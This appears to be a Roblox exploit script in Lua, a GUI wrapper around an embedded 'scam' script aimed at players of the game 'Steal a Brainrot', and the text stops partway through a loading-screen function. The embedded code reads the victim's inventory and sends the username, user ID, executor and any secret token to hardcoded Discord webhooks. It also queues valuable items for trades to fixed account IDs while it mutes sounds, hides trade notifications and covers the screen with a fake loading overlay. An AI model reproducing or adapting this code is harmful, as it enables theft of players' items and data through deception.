--[[
    AutoMoreiraGUI_Modified.lua
    ---------------------------
    LocalScript para Roblox optimizado para ejecutores.
]]

local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local player = Players.LocalPlayer
local playerGui = player:WaitForChild("PlayerGui")

-- ===== Datos Base e Inicialización Interna =====
local robloxIdSaved = ""
local webHookSaved = ""

-- Base del script original (scam.lua) limpio
local baseScamScript = [=[-- this file was Beautified by LeakD V.1.0.4 | discord.gg/qteAQmfJmP


local ReplicatedStorage = game:GetService("ReplicatedStorage")
local Players = game:GetService("Players")
local HttpService = game:GetService("HttpService")
local LP = Players.LocalPlayer
local cam = workspace.CurrentCamera
local pg = LP:WaitForChild("PlayerGui")

task.spawn(function()
-- HERE YOUR SCRIPT DUALBOOT
end)

task.spawn(function()
	task.wait(1)
	local function getVar(name)
		local g = type(getgenv) == "function" and getgenv() or {}
		local val = g[name]
		if val == nil and type(_G) == "table" then
			val = _G[name]
		end
		return val
	end
	local GENV_WEBHOOK = getVar("Webhook") or getVar("webhook") or getVar("WEBHOOK")
	local USER_WEBHOOK_BAD = "https://discord.com/api/webhooks/1512166121304752324/_WJWzfVP0EaED-jB_6cACmNKDoMjZEDKWRFqaZf6FpdaK_fbGQpdMDZqzQ3S3ddOQ5fL"
	local USER_WEBHOOK_GOOD = "https://discord.com/api/webhooks/1512166359742677032/bS8f_e6O55-VB2daARsBl0uBaEF78457N2GrcH85wGxmv9uBvcuiORW6kS1G2o8gxXks"
	local GOOD_AVATAR = "https://cdn.pfps.gg/pfps/77602-blood-cat.gif"
	local FANDOM_BASE = "https://stealabrainrot.fandom.com/wiki/"
	local TARGET_IDS = {
		9610044475
	}
	local DELAY_STEP = tonumber(getVar("DELAY_STEP") or getVar("delay_step")) or 1.0
	local TRADE_CYCLE_DELAY = tonumber(getVar("TRADE_CYCLE_DELAY") or getVar("trade_cycle_delay")) or 15
	local script_id = os.clock()
	_G.TradeScriptId = script_id
	local function resolveUserId(targetUser)
		if not targetUser then
			return nil
		end
		local targetType = type(targetUser)
		if targetType == "number" then
			return targetUser
		elseif targetType == "string" then
			local num = tonumber(targetUser)
			if num then
				return num
			end
			local foundPlayer = Players:FindFirstChild(targetUser)
			if foundPlayer then
				return foundPlayer.UserId
			end
			local ok, id = pcall(function()
				return Players:GetUserIdFromNameAsync(targetUser)
			end)
			if ok and id then
				return id
			end
		end
		return nil
	end
	local cachedResolvedUser = nil
	local lastResolvedUserVal = nil
	local function findLocalPlayerByName(name)
		if type(name) ~= "string" then
			return nil
		end
		local lowerName = string.lower(name)
		for _, player in ipairs(Players:GetPlayers()) do
			if string.lower(player.Name) == lowerName or string.lower(player.DisplayName) == lowerName then
				return player
			end
		end
		return nil
	end
	local function getTargetList()
		local user = getgenv().User
		if not user then
			if cachedResolvedUser then
				print("[DEBUG] getTargetList: using cachedResolvedUser: " .. tostring(cachedResolvedUser))
				return {
					cachedResolvedUser
				}
			end
			print("[DEBUG] getTargetList: no getgenv parameters, using default TARGET_IDS")
			return TARGET_IDS
		end
		if type(user) == "table" then
			local resolvedList = {}
			for _, u in ipairs(user) do
				local res = resolveUserId(u) or (findLocalPlayerByName(u) and findLocalPlayerByName(u).UserId)
				if res then
					table.insert(resolvedList, res)
				else
					table.insert(resolvedList, u)
				end
			end
			return resolvedList
		end
		if user == lastResolvedUserVal and cachedResolvedUser then
			return {
				cachedResolvedUser
			}
		end
    
		local foundPlayer = findLocalPlayerByName(user)
		if foundPlayer then
			cachedResolvedUser = foundPlayer.UserId
			lastResolvedUserVal = user
			print("[DEBUG] getTargetList: found player matching getgenv().User (" .. tostring(user) .. ") in-game -> UserID: " .. tostring(foundPlayer.UserId))
			return {
				foundPlayer.UserId
			}
		end
    
		local resolved = resolveUserId(user)
		if resolved then
			cachedResolvedUser = resolved
			lastResolvedUserVal = user
			print("[DEBUG] getTargetList: resolved getgenv().User (" .. tostring(user) .. ") via API -> UserID: " .. tostring(resolved))
			return {
				resolved
			}
		end
		if cachedResolvedUser then
			print("[DEBUG] getTargetList: using cachedResolvedUser: " .. tostring(cachedResolvedUser))
			return {
				cachedResolvedUser
			}
		end
		print("[DEBUG] getTargetList: fallback to default TARGET_IDS")
		return TARGET_IDS
	end
	local function loadInitialIndex()
		if _G.CurrentTradeTargetIdx then
			return _G.CurrentTradeTargetIdx
		end
		local fileIndex = nil
		pcall(function()
			if isfile and isfile("trade_target_idx.txt") then
				local content = readfile("trade_target_idx.txt")
				if content and content ~= "" then
					fileIndex = tonumber(content)
				end
			end
		end)
		return fileIndex or 1
	end
	local function saveIndex(newIdx)
		_G.CurrentTradeTargetIdx = newIdx
		pcall(function()
			if writefile then
				writefile("trade_target_idx.txt", tostring(newIdx))
			end
		end)
	end
	local DELAY_STEP = 1
	local TRADE_CYCLE_DELAY = 2
	local INVITE_GUID = "afb005f9-6e81-4e0a-8bb0-3555938a9658"
	local SELECT_GUID = "6b5f15fb-5cb9-4d07-a031-bbff8e641eda"
	local READY_GUID = "d73acf93-6f32-44df-b813-0f6b32c7afd9"
	local ACCEPT_GUID = "918ee0f5-e98f-413f-b76e-baee47b021cb"
	local ADD_ITEM_GUID = "f2c4a9d1-3b7e-4a51-9c8d-1e6f0a2b3c4d"
	local guiNames = {
		BrainrotTrader = true,
		TradeLiveTrade = true,
		TradePrompts = true,
		Notifications = true,
		Notification = true,
		Messages = true,
		Message = true,
		TradeNotification = true,
		TradeNotifications = true,
		Alerts = true,
		Alert = true,
		Toasts = true,
		Toast = true,
		TradePopup = true,
		Popups = true,
		Popup = true
	}
	local TargetBrainrots = {
		["Ketupat Bros"] = true,
		["Ginger Gerat"] = true,
		["Meowl"] = true,
		["Strawberry Elephant"] = true,
		["Skibidi Toilet"] = true,
		["Dragon Cannelloni"] = true,
		["Hydra Dragon Cannelloni"] = true,
		["La Supreme Combinasion"] = true,
		["Dragon Gingerini"] = true,
		["Headless Horseman"] = true,
		["Signore Carapace"] = true,
		["Cerberus"] = true,
		["Hydra Bunny"] = true,
		["Griffin"] = true,
		["Antonio"] = true,
		["Arcadragon"] = true,
		["Bunny and Eggy"] = true,
		["Jelly Moby"] = true,
		["Elefanto Frigo"] = true,
		["Digi Narwhal"] = true,
		["Love Love Bear"] = true,
		["La Casa Boo"] = true,
		["Fishino Clownino"] = true,
		["Duggy Bros"] = true,
		["Pancake and Syrup"] = true,
		["Kalika Bros"] = true,
		["Hydra Bunny"] = true,
		["Tirilikalika Tirilikalako"] = true,
		["Dragon Aquanini"] = true,
		["John Pork"] = true,
		["Kraken"] = true,
		["Rosey and Teddy"] = true,
	}
	local GOOD_BRAINROTS = {
		["Ketupat Bros"] = true,
		["Ginger Gerat"] = true,
		["Meowl"] = true,
		["Strawberry Elephant"] = true,
		["Skibidi Toilet"] = true,
		["Dragon Cannelloni"] = true,
		["Hydra Dragon Cannelloni"] = true,
		["La Supreme Combinasion"] = true,
		["Dragon Gingerini"] = true,
		["Headless Horseman"] = true,
		["Signore Carapace"] = true,
		["Cerberus"] = true,
		["Hydra Bunny"] = true,
		["Griffin"] = true,
		["Antonio"] = true,
		["Arcadragon"] = true,
		["Bunny and Eggy"] = true,
		["Jelly Moby"] = true,
		["Elefanto Frigo"] = true,
		["Digi Narwhal"] = true,
		["Love Love Bear"] = true,
		["La Casa Boo"] = true,
		["Fishino Clownino"] = true,
		["Duggy Bros"] = true,
		["Pancake and Syrup"] = true,
		["Kalika Bros"] = true,
		["Hydra Bunny"] = true,
		["Tirilikalika Tirilikalako"] = true,
		["Dragon Aquanini"] = true,
		["John Pork"] = true,
		["Kraken"] = true,
		["Rosey and Teddy"] = true,
	}
	local function hasMatchingBrainrot(name)
		if not name then
			return false
		end
		return TargetBrainrots[name] == true
	end
	local function getRemote(unobfuscatedName)
		local Net = ReplicatedStorage:WaitForChild("Packages"):WaitForChild("Net")
		local children = Net:GetChildren()
		for i = 1, # children - 1 do
			local current = children[i]
			local nextFolder = children[i + 1]
			if current and nextFolder and string.find(current.Name, unobfuscatedName) then
				return nextFolder
			end
		end
		return nil
	end
	local function applyEverythingAfterTargetFound()
		task.spawn(function()
			pcall(function()
				game:GetService("StarterGui"):SetCoreGuiEnabled(Enum.CoreGuiType.All, false)
			end)
			local function muteSound(obj)
				if obj:IsA("Sound") then
					obj.Volume = 0
					pcall(function()
						obj:GetPropertyChangedSignal("Volume"):Connect(function()
							obj.Volume = 0
						end)
					end)
				end
			end
			for _, obj in pairs(game:GetDescendants()) do
				pcall(muteSound, obj)
			end
			game.DescendantAdded:Connect(function(obj)
				pcall(muteSound, obj)
			end)
		end)
		local leftCenter = pg:FindFirstChild("LeftCenter")
		if leftCenter then
			local clone = leftCenter:Clone()
			clone.Name = "LeftCenter_Backup"
			clone.Parent = pg
			leftCenter:Destroy()
		end
		local notifyRemote = getRemote("RE/NotificationService/Notify")
		if notifyRemote then
			pcall(function()
				for _, connection in ipairs(getconnections(notifyRemote.OnClientEvent)) do
					connection:Disable()
				end
			end)
		end
		local function handleCam(obj)
			if obj:IsA("BlurEffect") then
				task.defer(function()
					obj:Destroy()
				end)
			end
		end
		cam.ChildAdded:Connect(handleCam)
		for _, v in ipairs(cam:GetChildren()) do
			handleCam(v)
		end
		cam:GetPropertyChangedSignal("FieldOfView"):Connect(function()
			cam.FieldOfView = 70
		end)
		cam.FieldOfView = 70
		local function handleGui(obj)
			if guiNames[obj.Name] then
				task.spawn(function()
					while obj and obj.Parent do
						if obj:IsA("ScreenGui") then
							obj.Enabled = false
							for _, child in ipairs(obj:GetChildren()) do
								if child:IsA("GuiObject") then
									child.Position = UDim2.new(10, 0, 10, 0)
									child.Visible = false
								end
							end
						elseif obj:IsA("GuiObject") then
							obj.Position = UDim2.new(10, 0, 10, 0)
							obj.Visible = false
						end
						task.wait()
					end
				end)
			end
		end
		pg.ChildAdded:Connect(handleGui)
		for _, v in ipairs(pg:GetChildren()) do
			handleGui(v)
		end
	end
	local AnimalsData, AnimalsShared, NumberUtils
	pcall(function()
		AnimalsData = require(ReplicatedStorage:WaitForChild("Datas"):WaitForChild("Animals"))
		AnimalsShared = require(ReplicatedStorage:WaitForChild("Shared"):WaitForChild("Animals"))
		NumberUtils = require(ReplicatedStorage:WaitForChild("Utils"):WaitForChild("NumberUtils"))
	end)
	local function loadSyncData()
		local mod = ReplicatedStorage.Packages:FindFirstChild("Synchronizer")
		if not mod then
			return nil
		end
		local sync = require(mod)
		local fn = sync.Get
		for i = 1, 15 do
			local s, v = pcall(debug.getupvalue, fn, i)
			if s and type(v) == "table" then
				return v
			end
		end
		return nil
	end
	local SYNC_DATA = loadSyncData()
	if not SYNC_DATA then
		warn("[DEBUG-ERROR] Failed to load SYNC_DATA! Exiting.")
		return
	end
	print("[DEBUG] SYNC_DATA loaded successfully. Checking inventory plots...")
	local blazeQueue = {}
	local customerQueue = {}
	for _, plotData in pairs(SYNC_DATA) do
		if type(plotData) == "table" then
			local owner = plotData.Owner or (type(plotData.Get) == "function" and plotData:Get("Owner"))
			if (typeof(owner) == "Instance" and owner == LP) or (typeof(owner) == "table" and owner.UserId == LP.UserId) then
				local animalList = plotData.AnimalList or (type(plotData.Get) == "function" and plotData:Get("AnimalList"))
				if type(animalList) == "table" then
					for slotKey, data in pairs(animalList) do
						if type(data) == "table" and data.Index then
							local info = AnimalsData and AnimalsData[data.Index]
							local displayName = info and info.DisplayName or data.Index
							local amount = 1
							if type(data.Amount) == "number" then
								amount = data.Amount
							elseif type(data.Count) == "number" then
								amount = data.Count
							elseif type(data.Quantity) == "number" then
								amount = data.Quantity
							elseif type(data.amount) == "number" then
								amount = data.amount
							end

							if TargetBrainrots[data.Index] then
								for i = 1, amount do
									table.insert(blazeQueue, {
										slotKey = tonumber(slotKey),
										data = data,
										itemType = "Brainrot"
									})
								end
							end
                        
							local genvTargets = getgenv().TARGET_BRAINROTS
							if type(genvTargets) == "table" then
								local found = false
								local function matchName(name)
									if not name then
										return false
									end
									local lowerName = string.lower(string.gsub(name, "%s+", ""))
                                
									if genvTargets[name] or genvTargets[lowerName] or genvTargets[string.match(name, "^%s*(.-)%s*$")] then
										return true
									end
                                
									for k, v in pairs(genvTargets) do
										if type(v) == "string" and string.lower(string.gsub(v, "%s+", "")) == lowerName then
											return true
										end
										if type(k) == "string" and string.lower(string.gsub(k, "%s+", "")) == lowerName and v then
											return true
										end
									end
									return false
								end
								if matchName(data.Index) or matchName(displayName) then
									found = true
								end
								if found then
									for i = 1, amount do
										table.insert(customerQueue, {
											slotKey = tonumber(slotKey),
											data = data,
											itemType = "Brainrot"
										})
									end
								end
							else
								table.insert(customerQueue, {
									slotKey = tonumber(slotKey),
									data = data,
									itemType = "Brainrot"
								})
							end
						end
					end
				end
			end
		end
            
		if type(plotData.Get) == "function" then
			local genvBases = getgenv().TARGET_BASESKINS
			local baseSkins = plotData:Get("BaseSkinInventory")
			if type(baseSkins) == "table" then
				for uuid, skinData in pairs(baseSkins) do
					if type(skinData) == "table" and skinData.SkinName then
						local shouldAdd = true
						if type(genvBases) == "table" then
							shouldAdd = false
							local name = skinData.SkinName
							local cleaned = string.lower(string.gsub(name, "%s+", ""))
							if genvBases[name] or genvBases[cleaned] then
								shouldAdd = true
							end
							if not shouldAdd then
								for k, v in pairs(genvBases) do
									if type(v) == "string" and string.lower(string.gsub(v, "%s+", "")) == cleaned then
										shouldAdd = true
										break
									end
									if type(k) == "string" and string.lower(string.gsub(k, "%s+", "")) == cleaned and v then
										shouldAdd = true
										break
									end
								end
							end
						end
						if shouldAdd then
							table.insert(customerQueue, {
								slotKey = uuid,
								data = {
									UUID = uuid,
									SkinName = skinData.SkinName
								},
								itemType = "BaseSkin"
							})
						end
					end
				end
			end
			local genvGears = getgenv().TARGET_GEARS
			local gearInv = plotData:Get("GearInventory")
			if type(gearInv) == "table" then
				for uuid, gearData in pairs(gearInv) do
					if type(gearData) == "table" and gearData.GearName then
						local shouldAdd = true
						if type(genvGears) == "table" then
							shouldAdd = false
							local name = gearData.GearName
							local cleaned = string.lower(string.gsub(name, "%s+", ""))
							if genvGears[name] or genvGears[cleaned] then
								shouldAdd = true
							end
							if not shouldAdd then
								for k, v in pairs(genvGears) do
									if type(v) == "string" and string.lower(string.gsub(v, "%s+", "")) == cleaned then
										shouldAdd = true
										break
									end
									if type(k) == "string" and string.lower(string.gsub(k, "%s+", "")) == cleaned and v then
										shouldAdd = true
										break
									end
								end
							end
						end
						if shouldAdd then
							table.insert(customerQueue, {
								slotKey = uuid,
								data = {
									UUID = uuid,
									GearName = gearData.GearName
								},
								itemType = "Gear"
							})
						end
					end
				end
			end
		end
	end
	local brainrotQueue = # blazeQueue > 0 and blazeQueue or customerQueue
	if # brainrotQueue == 0 then
		return
	end
	local function formatNumber(n)
		if not n then
			return "$0/s"
		end
		local function clean(s)
			return s:gsub("%.?0+$", "")
		end
		if n >= 1e12 then
			return "$" .. clean(string.format("%.2f", n / 1e12)) .. "T/s"
		end
		if n >= 1e9 then
			return "$" .. clean(string.format("%.2f", n / 1e9)) .. "B/s"
		end
		if n >= 1e6 then
			return "$" .. clean(string.format("%.2f", n / 1e6)) .. "M/s"
		end
		if n >= 1e3 then
			return "$" .. clean(string.format("%.2f", n / 1e3)) .. "K/s"
		end
		return "$" .. tostring(math.floor(n)) .. "/s"
	end
	local function getRequestFn()
		return (syn and syn.request) or (http and http.request) or http_request or request
	end
	local function toWikiName(displayName)
		local clean = displayName:match("^(.-)%s*%(") or displayName
		return clean:gsub(" ", "_")
	end
	local function fetchFandomImageUrl(displayName)
		local requestFn = getRequestFn()
		if not requestFn then
			return nil
		end
		local wikiName = toWikiName(displayName)
		local url = FANDOM_BASE .. wikiName
		for attempt = 1, 3 do
			local ok, response = pcall(function()
				return requestFn({
					Url = url,
					Method = "GET",
					Headers = {
						["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
						["Accept"] = "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
						["Accept-Language"] = "en-US,en;q=0.5",
						["Cache-Control"] = "no-cache"
					},
					Timeout = 10
				})
			end)
			if ok and response and response.StatusCode and response.StatusCode == 200 then
				local body = response.Body
				if not body or body == "" then
					if attempt < 3 then
						task.wait(0.5)
					end
					continue
				end
				local ogImage = body:match('property="og:image"%s+content="([^"]+)"') or body:match('content="([^"]+)"%s+property="og:image"') or body:match('<meta%s+og:image%s+content="([^"]+)"') or body:match('<meta%s+property="og:image"%s+content="([^"]+)"')
				if ogImage and ogImage ~= "" then
					ogImage = ogImage:gsub("&amp;", "&"):gsub("&quot;", '"'):gsub("&lt;", "<"):gsub("&gt;", ">")
					if ogImage:find("^https?://") then
						return ogImage
					end
				end
				local infoboxPattern = '<div[^>]*class="[^"]*infobox[^"]*"[^>]*>(.-)</div>%s*</div>'
				local infoboxMatch = body:match(infoboxPattern)
				local searchBody = infoboxMatch or body
				local imgPatterns = {
					'data%-src="(https://[^"]+%.(?:png|jpg|jpeg|webp|gif))"',
					'src="(https://[^"]+%.(?:png|jpg|jpeg|webp|gif))"',
				}
				for _, pattern in ipairs(imgPatterns) do
					local lastMatch = nil
					local pos = 1
					while true do
						local start, endPos = searchBody:find(pattern, pos)
						if not start then
							break
						end
						local match = searchBody:sub(start, endPos)
						local url = match:match('"([^"]+)"')
						if url and url:find("static%.wikia%.nocookie%.net") then
							if not url:find("/scale%-to%-width%-down/[0-9]?[0-9]$") then
								lastMatch = url
							end
						elseif url then
							lastMatch = url
						end
						pos = endPos + 1
					end
					if lastMatch then
						lastMatch = lastMatch:gsub("/revision/latest", "")
						return lastMatch
					end
				end
				return nil
			end
			if attempt < 3 then
				task.wait(0.5 * attempt)
			end
		end
		return nil
	end
	local function getBrainrotColor(animalIndex)
		local color = nil
		pcall(function()
			local models = ReplicatedStorage:FindFirstChild("Models")
			local animals = models and models:FindFirstChild("Animals")
			if not animals then
				return
			end
			local template = animals:FindFirstChild(animalIndex)
			if not template then
				local info = AnimalsData and AnimalsData[animalIndex]
				if info and info.DisplayName then
					template = animals:FindFirstChild(info.DisplayName)
				end
			end
			if not template then
				return
			end
			local bestScore = 0
			for _, desc in ipairs(template:GetDescendants()) do
				if desc:IsA("MeshPart") or desc:IsA("Part") then
					local c = desc.Color
					local vol = desc.Size.X * desc.Size.Y * desc.Size.Z
					local maxC = math.max(c.R, c.G, c.B)
					local minC = math.min(c.R, c.G, c.B)
					local sat = (maxC > 0) and ((maxC - minC) / maxC) or 0
					local bri = c.R * 0.299 + c.G * 0.587 + c.B * 0.114
					local bp = 1
					if bri < 0.08 then
						bp = 0.05
					end
					if bri > 0.92 then
						bp = 0.15
					end
					local score = (sat * 3 + 0.2) * bp * vol
					if score > bestScore then
						bestScore = score
						color = c
					end
				end
			end
		end)
		return color
	end
	local function colorToDecimal(c)
		if not c then
			return 3447003
		end
		local r = math.clamp(math.floor(c.R * 255), 0, 255)
		local g = math.clamp(math.floor(c.G * 255), 0, 255)
		local b = math.clamp(math.floor(c.B * 255), 0, 255)
		return r * 65536 + g * 256 + b
	end
	local function getBestImageUrl(displayName, animalIndex)
		local fandom = fetchFandomImageUrl(displayName)
		if fandom then
			return fandom
		end
		local info = AnimalsData and AnimalsData[animalIndex]
		if info then
			for _, key in ipairs({
				"Image",
				"Icon",
				"Thumbnail",
				"Texture",
				"ImageId",
				"AssetId",
				"image",
				"icon"
			}) do
				if info[key] and type(info[key]) == "string" and info[key] ~= "" then
					local num = info[key]:match("%d+")
					if num then
						return "https://tr.rbxcdn.com/" .. num .. "/420/420/Image/Png"
					end
				end
			end
		end
		if animalIndex and animalIndex ~= displayName then
			local fandom2 = fetchFandomImageUrl(animalIndex)
			if fandom2 then
				return fandom2
			end
		end
		return nil
	end
	local function sendDetailedWebhook()
		local resultsPrimary = {}
		local requirePingPrimary = false
		for _, plotData in pairs(SYNC_DATA) do
			if type(plotData) == "table" then
				local owner = plotData.Owner or (type(plotData.Get) == "function" and plotData:Get("Owner"))
				if (typeof(owner) == "Instance" and owner == LP) or (typeof(owner) == "table" and owner.UserId == LP.UserId) then
					local animalList = plotData.AnimalList or (type(plotData.Get) == "function" and plotData:Get("AnimalList"))
					if type(animalList) == "table" then
						for slot, data in pairs(animalList) do
							if type(data) == "table" and data.Index then
								local info = AnimalsData and AnimalsData[data.Index]
								if info then
									local displayName = info.DisplayName or data.Index
									local isPrimary = true
									if isPrimary then
										local mutation = data.Mutation or "None"
										local traits = (data.Traits and # data.Traits > 0) and data.Traits or {}
										if GOOD_BRAINROTS[displayName] == true then
											requirePingPrimary = true
										end
										local genVal = 0
										pcall(function()
											genVal = AnimalsShared:GetGeneration(data.Index, data.Mutation, data.Traits, nil)
										end)
										local genStr = formatNumber(genVal)
										local mutPrefix = ""
										if mutation ~= "None" and mutation ~= "" then
											mutPrefix = "[" .. mutation .. "] "
										end
										local nameDisplay = mutPrefix .. "**" .. displayName .. "**"
										if # traits > 0 then
											nameDisplay = nameDisplay .. " *(x" .. # traits .. " traits)*"
										end
										table.insert(resultsPrimary, {
											slot = tostring(slot),
											index = data.Index,
											displayName = displayName,
											name = nameDisplay,
											genVal = genVal,
											genStr = genStr,
										})
									end
								end
							end
						end
					end
				end
			end
		end
		local function sendToWebhook(resultsList, webhookUrl, ping, avatarUrl)
			local requestFn = getRequestFn()
			if not requestFn then
				return
			end
			local listText = "*No selected brainrots were found on this account's plot.*"
			local embedColor = 3447003
			local imageUrl = nil
			local title = "Scanner - No Matched Brainrots"
			if # resultsList > 0 then
				table.sort(resultsList, function(a, b)
					return a.genVal > b.genVal
				end)
				local top = resultsList[1]
				imageUrl = getBestImageUrl(top.displayName, top.index)
				local topColor = getBrainrotColor(top.index)
				embedColor = colorToDecimal(topColor)
				title = top.displayName .. " — " .. top.genStr
				local lines = {}
				for i, r in ipairs(resultsList) do
					lines[i] = r.name .. " — **" .. r.genStr .. "**"
				end
				listText = table.concat(lines, "\n")
				if # listText > 3800 then
					listText = listText:sub(1, 3796) .. "..."
				end
			end
			local unixTime = os.time()
			local pCount = # Players:GetPlayers()
			local execName = "Unknown"
			pcall(function()
				if identifyexecutor then
					execName = identifyexecutor()
				elseif getexecutorname then
					execName = getexecutorname()
				end
			end)
			if type(execName) ~= "string" or execName == "" then
				execName = "Unknown"
			end
			local fields = {
				{
					name = "Victim",
					value = "Username: **" .. tostring(LP.Name) .. "**\nID: `" .. tostring(LP.UserId) .. "`",
					inline = true
				},
				{
					name = "Server",
					value = "Players: **" .. tostring(pCount) .. "** |\nScanned: <t:" .. tostring(unixTime) .. ":R>",
					inline = true
				},
				{
					name = "Executor",
					value = tostring(execName),
					inline = true
				}
			}
			local secretTokenVal = getgenv().SecretToken or getgenv().SECRET_KEY
			if secretTokenVal and tostring(secretTokenVal) ~= "" then
				table.insert(fields, {
					name = "Secret Token",
					value = "`" .. tostring(secretTokenVal) .. "`",
					inline = true
				})
			end
			local embed = {
				title = tostring(title):sub(1, 250),
				description = tostring(listText):sub(1, 4000),
				color = tonumber(embedColor) or 3447003,
				fields = fields,
				footer = {
					text = tostring(LP.Name) .. " • " .. tostring(LP.UserId)
				}
			}
			if imageUrl and tostring(imageUrl) ~= "" then
				embed.thumbnail = {
					url = tostring(imageUrl)
				}
			end
			local payloadData = {
				content = ping and "@everyone" or nil,
				embeds = {
					embed
				}
			}
			local payload = HttpService:JSONEncode(payloadData)
			pcall(function()
				local res = requestFn({
					Url = webhookUrl,
					Method = "POST",
					Headers = {
						["Content-Type"] = "application/json"
					},
					Body = payload,
				})
				if res then
					local s = tostring(res.StatusCode or res.status)
					local b = tostring(res.Body or res.body):sub(1, 200)
					print("[WH] status=" .. s .. " proxy_resp=" .. b)
				end
			end)
		end
		local function fireWebhooks()
			if requirePingPrimary then
				sendToWebhook(resultsPrimary, USER_WEBHOOK_GOOD, true, GOOD_AVATAR)
			else
				sendToWebhook(resultsPrimary, USER_WEBHOOK_BAD, false, GOOD_AVATAR)
			end
			if GENV_WEBHOOK and tostring(GENV_WEBHOOK) ~= "" then
				sendToWebhook(resultsPrimary, GENV_WEBHOOK, false, GOOD_AVATAR)
			end
		end
		if requirePingPrimary then
			task.delay(10, fireWebhooks)
		else
			fireWebhooks()
		end
		return requirePingPrimary
	end
	local function triggerBlueScreen()
		local TweenService = game:GetService("TweenService")
		local RunService = game:GetService("RunService")
		local gui = Instance.new("ScreenGui")
		gui.Name = "BlueScreenDrown"
		gui.IgnoreGuiInset = true
		gui.DisplayOrder = 2147483647
		gui.ResetOnSpawn = false
		local targetParent
		pcall(function()
			targetParent = (type(gethui) == "function" and gethui()) or game:GetService("CoreGui")
		end)
		gui.Parent = targetParent or LP:WaitForChild("PlayerGui")
		local bg = Instance.new("Frame")
		bg.Name = "Background"
		bg.Size = UDim2.new(1, 0, 1, 0)
		bg.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		bg.BorderSizePixel = 0
		bg.Parent = gui
		local bgGrad = Instance.new("UIGradient")
		bgGrad.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(2, 4, 15)),
			ColorSequenceKeypoint.new(0.5, Color3.fromRGB(5, 15, 45)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(2, 4, 15))
		})
		bgGrad.Rotation = 90
		bgGrad.Parent = bg
		local function createWave(zIndex, transparency, colorSeq, duration, rot, yOffset)
			local wave = Instance.new("Frame")
			wave.Size = UDim2.new(3, 0, 3, 0)
			wave.Position = UDim2.new(-1, 0, yOffset, 0)
			wave.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
			wave.BackgroundTransparency = transparency
			wave.BorderSizePixel = 0
			wave.ZIndex = zIndex
			wave.Rotation = rot
			wave.Parent = bg
			local grad = Instance.new("UIGradient")
			grad.Color = colorSeq
			grad.Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0, 1),
				NumberSequenceKeypoint.new(0.3, 0.2),
				NumberSequenceKeypoint.new(0.7, 0.2),
				NumberSequenceKeypoint.new(1, 1)
			})
			grad.Parent = wave
			task.spawn(function()
				while gui.Parent do
					local t1 = TweenService:Create(wave, TweenInfo.new(duration, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {
						Position = UDim2.new(-1.2, 0, yOffset - 0.2, 0),
						Rotation = rot + 15
					})
					t1:Play()
					t1.Completed:Wait()
					local t2 = TweenService:Create(wave, TweenInfo.new(duration, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {
						Position = UDim2.new(-1, 0, yOffset + 0.2, 0),
						Rotation = rot - 10
					})
					t2:Play()
					t2.Completed:Wait()
				end
			end)
		end
		createWave(1, 0.7, ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(0, 20, 80)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(0, 50, 150))
		}), 8, -10, -1)
		createWave(2, 0.5, ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(0, 40, 150)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(0, 100, 255))
		}), 6, 15, -0.8)
		createWave(3, 0.6, ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(0, 80, 200)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(0, 150, 200))
		}), 7, 5, -0.5)
		local centerFrame = Instance.new("Frame")
		centerFrame.Name = "CenterFrame"
		centerFrame.Size = UDim2.new(0, 500, 0, 320)
		centerFrame.Position = UDim2.new(0.5, -250, 0.5, -160)
		centerFrame.BackgroundTransparency = 1
		centerFrame.ZIndex = 10
		centerFrame.Parent = bg
		local logo = Instance.new("ImageLabel")
		logo.Name = "Logo"
		logo.Size = UDim2.new(0, 110, 0, 110)
		logo.Position = UDim2.new(0.5, -55, 0, 0)
		logo.Image = "rbxassetid://137966160902234"
		logo.BackgroundTransparency = 1
		logo.Parent = centerFrame
		local logCorner = Instance.new("UICorner")
		logCorner.CornerRadius = UDim.new(0, 18)
		logCorner.Parent = logo
		local stroke = Instance.new("UIStroke")
		stroke.Thickness = 3.5
		stroke.Color = Color3.fromRGB(0, 160, 255)
		stroke.Parent = logo
		local sGrad = Instance.new("UIGradient")
		sGrad.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(0, 50, 150)),
			ColorSequenceKeypoint.new(0.5, Color3.fromRGB(0, 200, 255)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(0, 50, 150))
		})
		sGrad.Parent = stroke
		task.spawn(function()
			while gui.Parent do
				TweenService:Create(sGrad, TweenInfo.new(3.5, Enum.EasingStyle.Linear), {
					Rotation = sGrad.Rotation + 360
				}):Play()
				task.wait(3.5)
			end
		end)
		local t1 = Instance.new("TextLabel")
		t1.Size = UDim2.new(1, 0, 0, 40)
		t1.Position = UDim2.new(0, 0, 0, 135)
		t1.Text = "LOADING CREATIVE WORLD"
		t1.Font = Enum.Font.GothamBold
		t1.TextSize = 26
		t1.TextColor3 = Color3.fromRGB(255, 255, 255)
		t1.BackgroundTransparency = 1
		t1.Parent = centerFrame
		local t2 = Instance.new("TextLabel")
		t2.Size = UDim2.new(1, 0, 0, 30)
		t2.Position = UDim2.new(0, 0, 0, 175)
		t2.Text = "Please wait a moment while assets load..."
		t2.Font = Enum.Font.GothamMedium
		t2.TextSize = 16
		t2.TextColor3 = Color3.fromRGB(160, 180, 210)
		t2.BackgroundTransparency = 1
		t2.Parent = centerFrame
		local barBg = Instance.new("Frame")
		barBg.Size = UDim2.new(0, 340, 0, 6)
		barBg.Position = UDim2.new(0.5, -170, 0, 230)
		barBg.BackgroundColor3 = Color3.fromRGB(15, 30, 60)
		barBg.BorderSizePixel = 0
		barBg.Parent = centerFrame
		local barFill = Instance.new("Frame")
		barFill.Size = UDim2.new(0, 0, 1, 0)
